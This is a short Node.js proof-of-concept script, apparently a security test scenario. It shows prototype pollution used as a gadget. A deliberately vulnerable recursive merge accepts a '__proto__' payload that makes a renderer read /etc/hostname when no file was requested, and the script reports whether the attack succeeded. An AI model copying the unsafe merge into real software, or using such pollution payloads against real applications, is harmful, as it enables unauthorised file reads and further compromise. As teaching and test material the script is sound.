#! /usr/bin/env node
"use strict";

// Prototype pollution used as a gadget to reach a host file.
//
// Inheriting the injected property is what ECMAScript requires of every
// engine and gains nothing by itself. The harm is the second step: a renderer
// that was never asked to include a file reads one, because its fresh options
// object inherits the attacker's path.

const { readFileSync } = require("fs");

function vulnerableMerge(target, source) {
  for (const key of Object.keys(source)) {
    const value = source[key];
    if (value && typeof value === "object") {
      target[key] = target[key] || {};
      vulnerableMerge(target[key], value);
    } else {
      target[key] = value;
    }
  }
  return target;
}

function render(options) {
  return options.includeFile ? readFileSync(options.includeFile, "utf8") : "";
}

const payload = JSON.parse('{"__proto__":{"includeFile":"/etc/hostname"}}');
vulnerableMerge({}, payload);

const leaked = render({});
const attackSucceeded = leaked.length > 0;

console.log(
  JSON.stringify({
    scenario: "prototype_pollution_capability_escape",
    attack_succeeded: attackSucceeded,
    leaked_length: leaked.length,
  }),
);
